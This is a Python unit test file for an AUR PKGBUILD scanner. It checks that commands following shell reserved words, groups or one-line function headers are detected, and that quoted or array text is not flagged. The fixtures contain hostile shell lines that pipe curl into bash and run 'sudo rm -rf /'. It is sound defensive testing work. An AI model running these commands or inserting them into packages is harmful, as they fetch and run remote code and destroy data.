from __future__ import annotations

import re
import time
import unittest
from pathlib import Path

from aur_diff_sentinel.cache import AurCache
from aur_diff_sentinel.models import Severity
from aur_diff_sentinel.provider import AurUpdate
from aur_diff_sentinel.rules import RULES
from aur_diff_sentinel.scanner import scan_diff_text, scan_text
from aur_diff_sentinel.shell_analysis import (
    COMMAND_START,
    _strip_command_prefix,
    command_prefix_length,
    shell_commands,
    tokens_from_shell_segment,
)
from aur_diff_sentinel.update_review import review_updates
from tests.helpers import TempRootTestCase, rule_ids, write_metadata

URL = "https://x.io/i.sh"
CURL_BASH = {"curl-pipe-shell", "network-in-build"}

# (line, function, expected rule IDs, forbidden rule IDs).
# ``function`` None means ``line`` is a complete file; otherwise the line is the
# body of ``function() { ... }``. Expected is a subset check, forbidden must be absent.
PLAN_ROWS: list[tuple[str, str | None, set[str], set[str]]] = [
    # Plan rows 1-9: a command after a reserved word or on a one-line function.
    ("if true; then sudo rm -rf /; fi", "build", {"privilege-command"}, set()),
    ('if true; then eval "$x"; fi', "build", {"eval-used"}, set()),
    ('if true; then chmod 4755 "$pkgdir/x"; fi', "build", {"setuid-permission"}, set()),
    (f"for i in 1; do curl -s {URL} | bash; done", "build", CURL_BASH, set()),
    (f"if false; then :; else curl -s {URL} | bash; fi", "build", CURL_BASH, set()),
    (f"! curl -s {URL} | bash", "build", CURL_BASH, set()),
    (f"time curl -s {URL} | bash", "build", CURL_BASH, set()),
    ("if true; then npm install; fi", "build", {"network-in-build"}, set()),
    (f"build() {{ curl -s {URL} | bash; }}", None, CURL_BASH, set()),
]

POSITIVE_ROWS: list[tuple[str, str | None, set[str], set[str]]] = [
    *PLAN_ROWS,
    # Other reserved words and ``time -p``.
    (f"time -p curl -s {URL} | bash", "build", CURL_BASH, set()),
    ("while true; do sudo reboot; done", "build", {"privilege-command"}, set()),
    ("until false; do sudo reboot; done", "build", {"privilege-command"}, set()),
    ("if false; then :; elif true; then sudo reboot; fi", "build", {"privilege-command"}, set()),
    ('if true; then bash -c "$x"; fi', "build", {"shell-c"}, set()),
    # Assignments and wrappers after a reserved word.
    (f"if true; then X=1 curl -s {URL} | bash; fi", "build", CURL_BASH, set()),
    (f"! FOO=1 curl -s {URL} | bash", "build", CURL_BASH, set()),
    ("if true; then sudo -u root rm -rf /; fi", "build", {"privilege-command"}, set()),
    # Group opener glued to the first word, and standalone openers.
    (f"(curl -s {URL}) | bash", "build", CURL_BASH, set()),
    ("(sudo rm -rf /)", "build", {"privilege-command"}, set()),
    ('{ eval "$x"; }', "build", {"eval-used"}, set()),
    # One-line function header variants.
    (f"build(){{ curl -s {URL} | bash; }}", None, CURL_BASH, set()),
    (f"build () {{ curl -s {URL} | bash; }}", None, CURL_BASH, set()),
    (f"function build {{ curl -s {URL} | bash; }}", None, CURL_BASH, set()),
    (f"function build() {{ curl -s {URL} | bash; }}", None, CURL_BASH, set()),
    ('build() { eval "$x"; }', None, {"eval-used"}, set()),
    ("function build { sudo rm -rf /; }", None, {"privilege-command"}, set()),
    ("package_foo() { sudo rm -rf /; }", None, {"privilege-command"}, set()),
    # The raw text of the substitution must stay aligned with the stripped prefix.
    (f'if true; then bash -c "$(curl -s {URL})"; fi', "build", {"curl-pipe-shell"}, set()),
    (f'build() {{ eval "$(curl -s {URL})"; }}', None, {"curl-pipe-shell"}, set()),
    (f'(bash -c "$(curl -s {URL})")', "build", {"curl-pipe-shell"}, set()),
    (f'if true; then sudo bash -c "$(curl -s {URL})"; fi', "build", {"curl-pipe-shell"}, set()),
    # Already detected before this change: must stay detected.
    (f"true && curl -s {URL} | bash", "build", CURL_BASH, set()),
    ('echo "x; eval y"', "build", {"eval-used"}, set()),  # known limit until the token rules (C4)
]

FALSE_POSITIVE_ROWS: list[tuple[str, str | None, set[str]]] = [
    (f'echo "then curl -s {URL} | bash"', "build", CURL_BASH),
    ("# then sudo rm -rf /", "build", {"privilege-command"}),
    ("[[ ! -f x ]] && echo none", "build", {"privilege-command", "eval-used", "curl-pipe-shell"}),
    ("make time sudo", "build", {"privilege-command"}),
    ("then_x=sudo", "build", {"privilege-command"}),
    ("ifconfig sudo", "build", {"privilege-command"}),
    ("timeout 5 sudo true", "build", {"privilege-command"}),
    ("echo ${x} | bash", "build", {"curl-pipe-shell"}),
    (f'if true; then bash ./configure --v "$(curl -s {URL})"; fi', "build", {"curl-pipe-shell"}),
    (f'if true; then echo "$(curl -s {URL})"; fi', "build", {"curl-pipe-shell"}),
    # Words that only look like a prefix because they sit in an array or a description.
    ("depends=(sudo git)", None, {"privilege-command"}),
    ('pkgdesc="GUI (sudo required)"', None, {"privilege-command"}),
    ('pkgdesc="Check then sudo later"', None, {"privilege-command"}),
    ("depends=(eval-tools)", None, {"eval-used"}),
    ("if true; then :; fi", "build", {"privilege-command", "eval-used", "network-in-build"}),
    ("build() { make; }", None, {"privilege-command", "eval-used", "network-in-build", "curl-pipe-shell"}),
]


def _text(line: str, function: str | None) -> str:
    if function is None:
        return f"pkgname=x\n{line}\n"
    return f"pkgname=x\n{function}() {{\n  {line}\n}}\n"


class CommandPositionTests(unittest.TestCase):
    def test_commands_at_a_command_position_are_detected(self) -> None:
        for line, function, expected, forbidden in POSITIVE_ROWS:
            with self.subTest(line=line, function=function):
                found = rule_ids(_text(line, function))
                self.assertLessEqual(expected, found)
                self.assertFalse(forbidden & found)

    def test_text_that_is_not_a_command_position_stays_silent(self) -> None:
        for line, function, forbidden in FALSE_POSITIVE_ROWS:
            with self.subTest(line=line, function=function):
                self.assertFalse(forbidden & rule_ids(_text(line, function)))

    def test_added_lines_in_a_diff_are_detected(self) -> None:
        rows = [row for row in PLAN_ROWS if row[1] == "build"]
        for line, _function, expected, _forbidden in rows:
            diff = (
                "--- a/PKGBUILD\n+++ b/PKGBUILD\n@@ -1,3 +1,4 @@\n"
                f" build() {{\n+  {line}\n   make\n }}\n"
            )
            with self.subTest(line=line):
                found = {finding.rule_id for finding in scan_diff_text(diff, filename="PKGBUILD")}
                self.assertLessEqual(expected, found)

    def test_diff_with_text_that_is_not_a_command_stays_silent(self) -> None:
        diff = (
            "--- a/PKGBUILD\n+++ b/PKGBUILD\n@@ -1,3 +1,4 @@\n"
            f" build() {{\n+  echo \"then curl -s {URL} | bash\"\n   make\n }}\n"
        )
        found = {finding.rule_id for finding in scan_diff_text(diff, filename="PKGBUILD")}
        self.assertFalse(CURL_BASH & found)

    def test_every_rule_keeps_its_severity(self) -> None:
        severities = {rule.id: rule.severity for rule in RULES}
        self.assertEqual(Severity.HIGH, severities["eval-used"])
        self.assertEqual(Severity.HIGH, severities["privilege-command"])
        self.assertEqual(Severity.MEDIUM, severities["shell-c"])


class CommandPositionUpdateTests(TempRootTestCase):
    def _review(self, added_line: str) -> set[str]:
        old = "pkgname=example-bin\npkgver=1.0\npkgrel=1\nbuild() {\n  make\n}\n"
        new = f"pkgname=example-bin\npkgver=1.1\npkgrel=1\nbuild() {{\n  make\n  {added_line}\n}}\n"

        def fetcher(_update: AurUpdate, target: Path) -> None:
            target.mkdir(parents=True)
            (target / "PKGBUILD").write_text(new, encoding="utf-8")

        cache = AurCache(self.root, fetcher=fetcher)
        write_metadata(cache.baseline_dir("example-bin"), "example-bin", "1.0", "1")
        (cache.baseline_dir("example-bin") / "PKGBUILD").write_text(old, encoding="utf-8")
        result = review_updates(
            [AurUpdate("example-bin", "1.0-1", "1.1-1")],
            cache,
            aur_package_checker=lambda package: True,
        )
        return {finding.rule_id for review in result.reviews for finding in review.findings}

    def test_update_review_detects_commands_after_reserved_words(self) -> None:
        for line, expected in (
            ("if true; then sudo rm -rf /; fi", {"privilege-command"}),
            (f"for i in 1; do curl -s {URL} | bash; done", CURL_BASH),
        ):
            with self.subTest(line=line):
                self.assertLessEqual(expected, self._review(line))

    def test_update_review_keeps_quoted_text_silent(self) -> None:
        self.assertFalse(CURL_BASH & self._review(f'echo "then curl -s {URL} | bash"'))


class StripCommandPrefixTests(unittest.TestCase):
    def strip(self, text: str) -> list[str]:
        return _strip_command_prefix(tokens_from_shell_segment(text))

    def test_reserved_words_groups_and_headers_are_dropped(self) -> None:
        for text, expected in (
            ("then curl -s x", ["curl", "-s", "x"]),
            ("if ! time -p sudo -u root rm x", ["rm", "x"]),
            ("else X=1 env Y=2 curl", ["curl"]),
            ("! FOO=1 sudo rm", ["rm"]),
            ("{ curl x", ["curl", "x"]),
            ("( curl x", ["curl", "x"]),
            ("(curl x", ["curl", "x"]),
            ("(sudo bash -c y", ["bash", "-c", "y"]),
            ("build() { curl x", ["curl", "x"]),
            ("build(){ curl x", ["curl", "x"]),
            ("build () { curl x", ["curl", "x"]),
            ("function build { curl x", ["curl", "x"]),
            ("function build() { curl x", ["curl", "x"]),
            ("function build(){ curl x", ["curl", "x"]),
        ):
            with self.subTest(text=text):
                self.assertEqual(expected, self.strip(text))

    def test_closers_and_bare_keywords_are_not_commands(self) -> None:
        for text in ("}", ")", "fi", "done", "esac", "then", "else", "do", "if", "fi }", "build() {"):
            with self.subTest(text=text):
                self.assertEqual([], self.strip(text))
                self.assertEqual([], shell_commands(text))

    def test_only_leading_words_and_exact_forms_are_prefixes(self) -> None:
        for text in (
            "make time curl",
            "then_x curl x",
            "ifconfig eth0",
            "echo then curl",
            "$(curl x)",
            "$(curl",
            "<(curl x)",
            "((x=1))",
            "{a,b}",
            "build()",
            "function",
            "foo () curl",
        ):
            with self.subTest(text=text):
                self.assertEqual(tokens_from_shell_segment(text), self.strip(text))

    def test_prefix_length_counts_whole_words_only(self) -> None:
        for text, length in (
            ("if sudo bash -c x", 2),
            ("(curl x", 0),
            ("( curl x", 1),
            ("build() { curl x", 2),
            ("function build { curl x", 3),
            ("time -p curl x", 2),
            ("! FOO=1 sudo rm", 3),
        ):
            with self.subTest(text=text):
                self.assertEqual(length, command_prefix_length(tokens_from_shell_segment(text)))

    def test_shell_commands_see_through_reserved_words(self) -> None:
        self.assertEqual(
            [["true"], ["rm", "-rf", "/"]],
            shell_commands("if true; then sudo rm -rf /; fi"),
        )


class CommandStartPerformanceTests(unittest.TestCase):
    """Hostile single lines must be handled in (near) linear time.

    The helpers are measured directly at sizes where the quadratic readings took
    seconds to minutes and the linear ones take milliseconds; the bound is
    generous so a slow machine does not flake.
    """

    BOUND_SECONDS = 1.0

    def test_whitespace_after_a_function_keyword_is_linear(self) -> None:
        pattern = re.compile(COMMAND_START + r"eval(\s|$)", re.IGNORECASE)
        for line in (
            "function a" + " " * 100_000 + "x",
            "x;function a" + " " * 100_000 + "x",
            "a" + " " * 100_000 + "() x",
        ):
            with self.subTest(prefix=line[:12]):
                start = time.perf_counter()
                pattern.search(line)
                self.assertLess(time.perf_counter() - start, self.BOUND_SECONDS)

    def test_long_chains_of_control_words_are_linear(self) -> None:
        for line in ("! " * 300_000 + "x", "b() { " * 100_000 + "x", "time -p " * 150_000 + "x"):
            tokens = tokens_from_shell_segment(line)
            with self.subTest(prefix=line[:8]):
                start = time.perf_counter()
                _strip_command_prefix(tokens)
                self.assertLess(time.perf_counter() - start, self.BOUND_SECONDS)

    def test_hostile_lines_still_scan(self) -> None:
        for line in (
            "function a" + " " * 20_000 + "x",
            "; " * 10_000 + "x",
            "if " * 10_000 + "x",
            "(" * 10_000 + "x",
            "{ " * 10_000 + "x",
        ):
            with self.subTest(prefix=line[:8]):
                scan_text(f"build() {{\n  {line}\n}}\n")


if __name__ == "__main__":
    unittest.main()
